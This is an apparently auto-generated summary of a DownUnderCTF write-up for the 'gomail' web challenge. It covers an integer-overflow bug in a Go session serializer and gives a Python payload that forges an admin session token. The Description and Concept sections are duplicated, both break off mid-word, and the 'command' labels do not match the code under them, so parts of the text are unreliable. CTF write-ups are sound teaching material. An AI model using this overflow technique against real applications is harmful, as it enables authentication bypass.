# gomail

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7F42CA41391048C2`
> Repository: downunderctf/Challenges_2025_Public
> Original path: web/gomail/solve/WRITEUP.md
> Source: https://github.com/downunderctf/Challenges_2025_Public/blob/f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b/web/gomail/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Challenges 2025 Public
**Difficulty:** 

## Description

gomail ============ The application is a simple golang web application, where the flag is saved as an email for the "mc-fat@monke.zip" email. The application has two endpoints: Looking at the POST /login endpoint, it shows that if "mc-fat@monke.zip" is provided as the email in the JSON request then it validates the password and otherwise it creates a guest session. Trying to login as "mc-fat@monke.zip" performs a password validation check, where if it fails it sets the email to "guest" and IsAdmin = false. If an email is provided besides "mc-fat@monke.zip", then a guest session token is created using the user provided email. Digging into how the session claims are serialised in the authentication token, there is an integer overflow bug with the writing of the email input. Casts the int (signed integer at least 32 bits) to uint16, which silently overflows if the length of the email is ove

## Concept

gomail ============ The application is a simple golang web application, where the flag is saved as an email for the "mc-fat@monke.zip" email. The application has two endpoints: Looking at the POST /login endpoint, it shows that if "mc-fat@monke.zip" is provided as the email in the JSON request then it validates the password and otherwise it creates a guest session. Trying to login as "mc-fat@monke.zip" performs a password validation check, where if it fails it sets the email to "guest" and IsAdmin = false. If an email is provided besides "mc-fat@monke.zip", then a guest session token is created using the user provided email. Digging into how the session claims are serialised in the authentication token, there is an integer overflow bug with the writing of the email input. Casts the int (signed integer at least 32 bits) to uint16, which silently overflows if the length of the email is ove

## Objective

Reproduce the documented solution for gomail and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
app-1  | [GIN-debug] POST   /login                    --> main.LoginHandler (5 handlers)
app-1  | [GIN-debug] GET    /emails                   --> main.GetEmailsHandler (6 handlers)

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```go
...

var fatMonkeEmail = "mc-fat@monke.zip"
var guestEmail = "guest"

var fatMonkePass = make([]byte, 64)
var _, _ = rand.Read(fatMonkePass)

var userLogins = map[string][]byte{
	fatMonkeEmail: fatMonkePass, 
}

...

type loginReq struct {
	Email    string `json:"email" binding:"required,email"`
	Password string `json:"password" binding:"required"`
}

func LoginHandler(c *gin.Context) {
	var lr loginReq
	var err error

	if err = c.BindJSON(&lr); err != nil {
		c.JSON(http.StatusBadRequest, gin.H{
			"error": "error reading json",
		})
		return
	}

	isAdmin := false
	usrPass := userLogins[lr.Email] 
	if usrPass != nil {
		if subtle.ConstantTimeCompare([]byte(lr.Password), usrPass) == 1 {
			isAdmin = true
		} else {
			lr.Email = guestEmail
		}
	}
	sH, exists := c.Get("sessionHandler")
	if !exists {
		c.JSON(http.StatusInternalServerError, gin.H{
			"error": "could not get session handler",
		})
		return
	}

	token, err := sH.(session.Session).Encode(lr.Email, isAdmin) 

	if err != nil {
		c.JSON(http.StatusBadRequest, gin.H{
			"error": err,
		})
		return
	}
	c.JSON(http.StatusOK, gin.H{
		"token": token,
	})
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```go
func (ss *SessionSerializer) writeLength(l int) {
	el := uint16(l) 
	ss.growBuf(2)
	bs := make([]byte, 2)
	binary.LittleEndian.PutUint16(bs, el)
	ss.buf.Write(bs)
}

func (ss *SessionSerializer) writeEmail(email string) {
	ss.writeLength(len(email))
	ss.buf.WriteString(email) 
}

...

func (ss *SessionSerializer) Serialize(s *SessionClaims) ([]byte, error) {
	ss.writeEmail(s.Email)
	ss.writeExpiry(s.Expiry)
	ss.writeIsAdmin(s.IsAdmin)
	return io.ReadAll(ss.buf)
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
"mc-fat@monke.zip" + "z"*8 +"t" + "A"*((1 << 16) - 9)
```

## Source

- Repository: `downunderctf/Challenges_2025_Public`
- Path: `web/gomail/solve/WRITEUP.md`
- Commit: `f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b`
- URL: https://github.com/downunderctf/Challenges_2025_Public/blob/f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b/web/gomail/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
